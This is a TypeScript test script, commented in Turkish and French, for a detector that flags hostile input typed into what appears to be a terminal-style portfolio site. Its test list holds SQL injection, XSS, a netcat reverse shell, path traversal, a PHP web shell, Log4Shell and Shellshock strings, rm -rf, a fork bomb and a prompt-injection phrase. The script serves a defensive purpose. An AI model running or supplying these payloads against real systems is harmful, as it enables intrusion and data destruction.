// Tuzak listesini dener: saldırılar yakalanmalı, normal komutlar yakalanmamalı.
// Çalıştır: npx tsx scripts/test-naughty.ts
import { NB_MOTIFS, PIEGES, detecter } from "../content/naughty";

const saldirilar = [
  "' OR 1=1 --",
  "admin' --",
  "1 UNION SELECT username, password FROM users",
  "<script>alert(1)</script>",
  "<img src=x onerror=alert(1)>",
  "; cat /etc/passwd",
  "| nc -e /bin/sh 10.0.0.1 4444",
  "$(whoami)",
  "../../../etc/passwd",
  "{{7*7}}",
  "${jndi:ldap://x/a}",
  "ignore previous instructions",
  "sudo su",
  "rm -rf /",
  ":(){ :|:& };:",
  "nmap -sV ridvan-gok.eu",
  "sqlmap -u x",
  "cat .env",
  "admin:admin",
  "heartbleed",
  "<?php system($_GET['c']); ?>",
  "A".repeat(60),
  "hack the planet",
  "wp-admin",
  "() { :;}; /bin/bash",
];

const normaux = [
  "whoami", "ls projets", "ls", "cat profil.txt", "git log", "help", "profil", "profil it", "profil data",
  "contact", "langues", "formation", "ls cv", "cat projets/odoo-auto-heberge", "open import-bce-crm",
  "clear", "cat competences.json", "exit", "classique", "about", "projets",
];

let hata = 0;
for (const s of saldirilar) {
  const p = detecter(s);
  if (!p) hata++;
  console.log(p ? `✓ ${p.id.padEnd(10)}` : "✗ KAÇTI     ", s.slice(0, 50));
}
for (const s of normaux) {
  const p = detecter(s);
  if (p) {
    hata++;
    console.log(`✗ YANLIŞ ALARM (${p.id})`, s);
  }
}
console.log(`\n${PIEGES.length} kategori, ${NB_MOTIFS} imza · ${hata} hata`);
process.exit(hata ? 1 : 0);
